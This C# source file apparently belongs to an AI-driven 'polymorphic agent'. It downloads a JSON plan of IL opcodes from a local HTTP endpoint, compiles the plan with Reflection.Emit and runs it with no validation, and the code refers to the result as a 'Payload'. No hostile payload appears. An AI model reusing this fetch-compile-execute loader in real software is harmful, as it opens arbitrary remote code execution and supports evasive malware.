using System.Reflection;
using System.Reflection.Emit;
using System.Text.Json;

namespace AiPolymorphicAgent
{
    public class Program
    {
        public delegate void DynamicAction();
        private static readonly Dictionary<string, OpCode> _opCodeCache = new Dictionary<string, OpCode>();

        static async Task Main(string[] args)
        {
            try
            {
                var plan = await FetchExecutionPlan("http://localhost:5001/generate-task");

                Console.WriteLine($"Received {plan.Instructions.Count} instructions.");

                var action = BuildDynamicMethod(plan);

                //Console.WriteLine("Executing Payload...");
                action();
                Console.WriteLine("Execution Complete.");
            }
            catch (Exception ex)
            {
                Console.WriteLine($"--ERROR: {ex.Message}--");
            }
            Console.ReadKey();
        }

        static DynamicAction BuildDynamicMethod(InstructionSet plan)
        {
            var method = new DynamicMethod("AiMethod", typeof(void), Type.EmptyTypes);
            var il = method.GetILGenerator();   

            //setup locals
            if (plan.Locals != null)
            {
                foreach (var loc in plan.Locals)
                    il.DeclareLocal(ResolveType(loc));
            }

            //branching
            Dictionary<string, Label> labels = new Dictionary<string, Label>();

            foreach (var instr in plan.Instructions)
            {
                //Pattern: If Op is "Label", the "Value" is the Label Name
                if (instr.Op.Equals("Label", StringComparison.OrdinalIgnoreCase))
                {
                    string lblName = instr.Value ?? "Unknown";
                    if (!labels.ContainsKey(lblName))
                        labels[lblName] = il.DefineLabel();
                }
            }

            //build instructions
            foreach (var instr in plan.Instructions)
            {
                // If this instruction marks a label, mark it in IL
                if (instr.Op.Equals("Label", StringComparison.OrdinalIgnoreCase))
                {
                    if (labels.TryGetValue(instr.Value, out var lbl))
                        il.MarkLabel(lbl);
                    continue; 
                }

                //ai sometimes hallucinates locals
                if ((instr.Op.StartsWith("Stloc_", StringComparison.OrdinalIgnoreCase) ||
             instr.Op.StartsWith("Ldloc_", StringComparison.OrdinalIgnoreCase)) &&
             instr.Op.Length > 6)
                {
                    // Parse the suffix (e.g. "5" from "Stloc_5")
                    string suffix = instr.Op.Substring(6);
                    if (int.TryParse(suffix, out int index))
                    {
                        if (index > 3)
                        {
                            // Convert "Stloc_5" -> Op: "Stloc_S", Value: "5"
                            string prefix = instr.Op.Substring(0, 5); // "Stloc" or "Ldloc"
                            instr.Op = prefix + "_S";
                            instr.Value = index.ToString();
                        }
                    }
                }

                OpCode code = GetOpCode(instr.Op);

                switch (code.OperandType)
                {
                    case OperandType.InlineString:
                        il.Emit(code, instr.Value ?? "");
                        break;
                    case OperandType.InlineI:
                        il.Emit(code, int.Parse(instr.Value ?? "0"));
                        break;
                    case OperandType.ShortInlineI: 
                        il.Emit(code, sbyte.Parse(instr.Value ?? "0"));
                        break;
                    case OperandType.ShortInlineR:
                        il.Emit(code, float.Parse(instr.Value ?? "0"));
                        break;
                    case OperandType.InlineI8:
                        il.Emit(code, long.Parse(instr.Value ?? "0"));
                        break;
                    case OperandType.InlineR: 
                        il.Emit(code, double.Parse(instr.Value ?? "0"));
                        break;
                    case OperandType.InlineBrTarget:
                    case OperandType.ShortInlineBrTarget:
                        string targetLabel = !string.IsNullOrEmpty(instr.Value) ? instr.Value : instr.Target;

                        if (string.IsNullOrEmpty(targetLabel))
                            throw new Exception($"Branch instruction '{instr.Op}' is missing a Label Name in 'Value' or 'Target'.");

                        if (labels.TryGetValue(targetLabel, out var jumpLbl))
                        {
                            il.Emit(code, jumpLbl);
                        }
                        else
                        {
                            throw new Exception($"Jump target label '{targetLabel}' not found. Available labels: {string.Join(", ", labels.Keys)}");
                        }
                        break;
                    case OperandType.InlineSwitch:
                        //use the 'Params' list to hold the Label Names for the switch
                        if (instr.Params == null || instr.Params.Count == 0)
                            throw new Exception("Switch instruction requires a list of Label Names in 'Params'.");

                        Label[] jumpTable = new Label[instr.Params.Count];
                        for (int i = 0; i < instr.Params.Count; i++)
                        {
                            string lblName = instr.Params[i];
                            if (labels.TryGetValue(lblName, out var l))
                            {
                                jumpTable[i] = l;
                            }
                            else
                            {
                                throw new Exception($"Switch target label '{lblName}' not found.");
                            }
                        }
                        il.Emit(code, jumpTable);
                        break;
                    case OperandType.ShortInlineVar:
                        il.Emit(code, byte.Parse(instr.Value ?? "0"));
                        break;
                    case OperandType.InlineVar:
                        il.Emit(code, short.Parse(instr.Value ?? "0"));
                        break;
                    case OperandType.InlineField:
                        il.Emit(code, ResolveField(instr.Target, instr.Value));
                        break;
                    case OperandType.InlineTok:
                        il.Emit(code, ResolveType(instr.Value));
                        break;
                    case OperandType.InlineMethod:
                        string target = instr.Target;
                        string meth = instr.Method;
                        List<string> p = instr.Params;

                        // Fix combined names
                        if (!string.IsNullOrEmpty(meth) && target.EndsWith("." + meth))
                            target = target.Substring(0, target.LastIndexOf("." + meth));

                        // Fix Constructor OpCode
                        if (meth == ".ctor" && code == OpCodes.Call) code = OpCodes.Newobj;

                        var member = ResolveMethod(target, meth, p);

                        if (member is ConstructorInfo ctor) il.Emit(code, ctor);
                        else if (member is MethodInfo methodInfo) il.Emit(code, methodInfo);
                        break;
                    case OperandType.InlineType:
                        il.Emit(code, ResolveType(instr.Value));
                        break;
                    default:
                        il.Emit(code);
                        break;
                }
            }

            //incase ai forgets to add ret
            var lastInstr = plan.Instructions.LastOrDefault();
            if (lastInstr == null || !lastInstr.Op.Equals("Ret", StringComparison.OrdinalIgnoreCase))
            {
                il.Emit(OpCodes.Ret);
            }

            return (DynamicAction)method.CreateDelegate(typeof(DynamicAction));
        }

        static FieldInfo ResolveField(string typeName, string fieldName)
        {
            Type t = ResolveType(typeName);
            var field = t.GetField(fieldName, BindingFlags.Public | BindingFlags.Static | BindingFlags.Instance | BindingFlags.NonPublic);
            if (field == null) throw new MissingFieldException($"Field '{fieldName}' not found in '{typeName}'");
            return field;
        }

        static Type ResolveType(string typeName)
        {
            if (string.IsNullOrEmpty(typeName)) return typeof(void);

            var type = Type.GetType(typeName);
            if (type != null) return type;

            foreach (var asm in AppDomain.CurrentDomain.GetAssemblies())
            {
                type = asm.GetType(typeName);
                if (type != null) return type;
            }

            try
            {
                var asm = Assembly.Load(typeName);
                type = asm.GetType(typeName);
                if (type != null) return type;
            }
            catch { }

            //Nested Namespace Fallback
            try
            {
                if (typeName.Contains('.'))
                {
                    string parentAsm = typeName;
                    while (parentAsm.LastIndexOf('.') > 0)
                    {
                        parentAsm = parentAsm.Substring(0, parentAsm.LastIndexOf('.'));
                        try
                        {
                            var asm = Assembly.Load(parentAsm);
                            var t = asm.GetType(typeName);
                            if (t != null) return t;
                        }
                        catch { }
                    }
                }
            }
            catch { }

            throw new TypeLoadException($"Cannot resolve type: {typeName}");
        }

        static MethodBase ResolveMethod(string typeName, string methodName, List<string> paramTypes)
        {
            Type t = ResolveType(typeName);
            Type[] pTypes = paramTypes == null
                ? Type.EmptyTypes
                : paramTypes.Select(ResolveType).ToArray();

            //handle newobj
            if (methodName == ".ctor" || methodName == "Constructor")
            {
                var ctor = t.GetConstructor(pTypes);
                if (ctor == null) throw new MissingMethodException($"Constructor not found for: {typeName}");
                return ctor;
            }

            var m = t.GetMethod(methodName, pTypes);
            if (m == null) throw new MissingMethodException($"Method not found: {typeName}.{methodName}");
            return m;
        }

        static OpCode GetOpCode(string name)
        {
            if (_opCodeCache.ContainsKey(name)) return _opCodeCache[name];
            var field = typeof(OpCodes).GetField(name, BindingFlags.Public | BindingFlags.Static | BindingFlags.IgnoreCase);
            if (field == null) throw new Exception($"Unknown OpCode: {name}");
            var op = (OpCode)field.GetValue(null);
            _opCodeCache[name] = op;
            return op;
        }

        static async Task<InstructionSet> FetchExecutionPlan(string url)
        {
            using (var client = new HttpClient())
            {
                client.Timeout = TimeSpan.FromMinutes(5);
                string json = await client.GetStringAsync(url);
                Console.WriteLine(json);
                var options = new JsonSerializerOptions
                {
                    PropertyNameCaseInsensitive = true
                };
                return JsonSerializer.Deserialize<InstructionSet>(json, options);
            }
        }

        public class InstructionSet
        {
            public List<string> Locals { get; set; }
            public List<InstructionDto> Instructions { get; set; }
        }

        public class InstructionDto
        {
            public string Op { get; set; }
            public string Type { get; set; }
            public string Value { get; set; }
            public string Target { get; set; }
            public string Method { get; set; }
            public List<string> Params { get; set; }
        }
    }
}